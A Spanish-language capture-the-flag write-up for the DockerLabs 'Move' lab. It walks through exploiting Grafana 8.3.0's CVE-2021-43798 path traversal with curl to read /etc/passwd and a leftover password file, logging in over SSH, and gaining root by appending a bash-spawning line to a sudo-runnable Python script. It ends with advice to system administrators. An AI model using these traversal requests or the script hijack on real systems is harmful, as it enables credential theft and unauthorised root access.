# Move (DockerLabs) — Writeup

Dificultad: fácil

Esta máquina es de las que te hacen sonreír si tienes un poco de ojo clínico con las versiones de software. Se presenta como un entorno sencillo donde el fallo no es una configuración rebuscada, sino dejar un servicio expuesto que ya tiene su reputación en los archivos de CVEs. Si te gusta picar código o curiosear en directorios que no deberías, aquí vas a estar en tu salsa.

IP de laboratorio: `172.17.0.2`

---

## Planteamiento

El objetivo es aprovechar una vulnerabilidad conocida en Grafana para sacar credenciales que no deberían estar ahí. Una vez dentro, la cosa se resume en mirar qué permisos tenemos y ver cómo podemos romper el esquema de privilegios modificando un script que el sistema nos deja tocar.

---

## Paso 0: desplegar el laboratorio

```bash
unzip move.zip
sudo bash auto_deploy.sh move.tar
```

---

## Paso 1: escaneo de puertos

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 172.17.0.2
```

El escaneo devuelve los puertos 21, 22, 80 y 3000 abiertos. El 21 y 22 son los de siempre, pero el 3000 es la clave aquí porque aloja Grafana. Cuando veo un Grafana viejo mi cerebro se va directo a buscar vulnerabilidades antiguas, porque es raro que alguien mantenga la versión 8.3.0 sin parchear si sabe un mínimo de lo que hace.

---

## Paso 2: explotación de Grafana (CVE-2021-43798)

No hace falta calentarse la cabeza con payloads complejos. Esta versión de Grafana es vulnerable a un Directory Traversal que te permite leer archivos del sistema simplemente navegando por la URL. Probé a leer /etc/passwd y, efectivamente, ahí estaba el usuario freddy.

Después de curiosear un poco por el sistema de archivos, encontré un fichero bastante sospechoso en /tmp/pass.txt. Ahí estaba la contraseña. Con el usuario freddy y esa contraseña, la entrada por SSH es directa. Me mosquea bastante lo fácil que es a veces obtener credenciales que alguien dejó "olvidadas" en una carpeta temporal, es un error de novato total.

```bash
curl --path-as-is http://172.17.0.2:3000/public/plugins/alertlist/../../../../../../../../../../etc/passwd
curl --path-as-is http://172.17.0.2:3000/public/plugins/alertlist/../../../../../../../../../../tmp/pass.txt
ssh freddy@172.17.0.2
```

---

## Paso 3: escalada de privilegios

Ya dentro, lo primero es el comando de rigor: sudo -l. Resulta que freddy puede ejecutar /opt/maintenance.py como root sin poner contraseña. Y lo mejor de todo es que el dueño del archivo soy yo mismo. Si el sistema me deja editar el código que root ejecuta, básicamente me está entregando las llaves del reino.

Solo tuve que añadir una línea al script para que lanzara un /bin/bash cuando se ejecutara. En cuanto lancé el comando sudo, la shell me cambió el prompt a root.

```bash
sudo -l
ls -l /opt/maintenance.py
echo "import os; os.system('/bin/bash')" >> /opt/maintenance.py
sudo /usr/bin/python3 /opt/maintenance.py
```

---

## Conclusión

La lección aquí es clara: no basta con tener el software actualizado, también hay que limpiar lo que dejamos en carpetas temporales y revisar qué scripts pueden tocar los usuarios normales. Es increíble cómo un acceso tan sencillo a un archivo de texto puede tirar abajo toda una estructura de seguridad.

Si te dedicas a administrar servidores, por favor, revisa bien los permisos de los archivos que ejecutas como sudo. A veces nos volvemos locos buscando exploits de día cero cuando el verdadero agujero es un script editable por cualquiera.

---

Basado en el writeup de borazuwarah: https://seguridad.pabloramirez.es/writeup.php?id=97
